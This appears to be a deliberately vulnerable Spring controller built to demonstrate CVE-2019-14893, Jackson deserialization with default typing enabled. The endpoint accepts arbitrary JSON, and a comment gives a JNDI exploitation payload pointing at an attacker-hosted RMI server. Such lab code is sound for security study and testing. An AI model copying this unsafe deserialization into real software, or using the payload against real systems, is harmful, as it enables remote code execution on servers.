package com.vuln;

import org.springframework.web.bind.annotation.*;
import org.springframework.http.ResponseEntity;
import org.springframework.http.MediaType;
import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.databind.JsonNode;

/**
 * Controller exposing CVE-2019-14893 vulnerability
 * Polymorphic deserialization with enableDefaultTyping() allows RCE
 */
@RestController
public class VulnerableController {

    private final ObjectMapper objectMapper;

    public VulnerableController(ObjectMapper objectMapper) {
        this.objectMapper = objectMapper;
        System.out.println("[VULN] VulnerableController initialized with unsafe ObjectMapper");
    }

    @GetMapping("/")
    public ResponseEntity<String> health() {
        return ResponseEntity.ok("Jackson Databind RCE Demo - CVE-2019-14893 - enableDefaultTyping() ENABLED");
    }

    @GetMapping("/api/health")
    public ResponseEntity<String> apiHealth() {
        return ResponseEntity.ok("{\"status\":\"healthy\",\"cve\":\"CVE-2019-14893\",\"vulnerable\":true,\"config\":\"enableDefaultTyping()\"}");
    }

    /**
     * VULNERABLE: Accepts arbitrary JSON and deserializes using ObjectMapper with enableDefaultTyping()
     * CVE-2019-14893: Attacker can specify type as JNDIConfiguration to trigger JNDI lookup
     *
     * Exploitation payload:
     * ["org.apache.commons.configuration.JNDIConfiguration", {"prefix": "rmi://attacker.com:1099/Exploit"}]
     * or
     * ["org.apache.commons.configuration2.JNDIConfiguration", {"prefix": "rmi://attacker.com:1099/Exploit"}]
     */
    @PostMapping(value = "/vulnerable/deserialize",
                 consumes = MediaType.APPLICATION_JSON_VALUE,
                 produces = MediaType.APPLICATION_JSON_VALUE)
    public ResponseEntity<String> deserialize(@RequestBody String json) {
        try {
            System.out.println("[VULN] Received deserialization request");
            System.out.println("[VULN] Payload: " + json.substring(0, Math.min(500, json.length())));

            // VULNERABLE: Deserialize with enableDefaultTyping()
            // This allows attacker to specify arbitrary types in JSON
            Object obj = objectMapper.readValue(json, Object.class);

            System.out.println("[VULN] Deserialized object type: " + obj.getClass().getName());

            if (obj != null) {
                return ResponseEntity.ok("{\"success\":true,\"type\":\"" + obj.getClass().getName() + "\",\"message\":\"Deserialization completed\"}");
            } else {
                return ResponseEntity.ok("{\"success\":true,\"type\":\"null\",\"message\":\"Deserialization returned null\"}");
            }

        } catch (Exception e) {
            System.err.println("[VULN] Deserialization error: " + e.getClass().getName() + ": " + e.getMessage());
            e.printStackTrace();

            // Check if this is a blacklist error (vulnerability is patched)
            String errorMsg = e.getMessage() != null ? e.getMessage() : "Unknown error";
            if (errorMsg.contains("Illegal type") || errorMsg.contains("not allowed") || errorMsg.contains("blocked")) {
                return ResponseEntity.status(403)
                    .body("{\"error\":\"blocked\",\"message\":\"Type was blocked by Jackson blacklist - vulnerability may be patched\",\"details\":\"" + errorMsg.replace("\"", "'") + "\"}");
            }

            // JNDI connection errors indicate successful exploitation attempt
            if (errorMsg.contains("JNDI") || errorMsg.contains("javax.naming") || errorMsg.contains("rmi://") || errorMsg.contains("ldap://") ||
                errorMsg.contains("NamingException") || errorMsg.contains("CommunicationException") || errorMsg.contains("ServiceUnavailableException")) {
                return ResponseEntity.status(500)
                    .body("{\"error\":\"jndi_triggered\",\"cve\":\"CVE-2019-14893\",\"message\":\"JNDI lookup was attempted - vulnerability confirmed!\",\"details\":\"" + errorMsg.replace("\"", "'") + "\"}");
            }

            return ResponseEntity.status(500)
                .body("{\"error\":\"" + e.getClass().getSimpleName() + "\",\"message\":\"" + errorMsg.replace("\"", "'").substring(0, Math.min(200, errorMsg.length())) + "\"}");
        }
    }

    /**
     * Endpoint to check ObjectMapper configuration
     */
    @GetMapping("/config")
    public ResponseEntity<String> checkConfig() {
        try {
            // Test if enableDefaultTyping is active by checking if we can deserialize with type info
            String testJson = "[\"java.util.ArrayList\",[]]";
            Object result = objectMapper.readValue(testJson, Object.class);
            return ResponseEntity.ok("{\"defaultTypingEnabled\":true,\"resultType\":\"" + result.getClass().getName() + "\",\"vulnerable\":true}");
        } catch (Exception e) {
            return ResponseEntity.ok("{\"defaultTypingEnabled\":false,\"error\":\"" + e.getMessage() + "\",\"vulnerable\":false}");
        }
    }
}
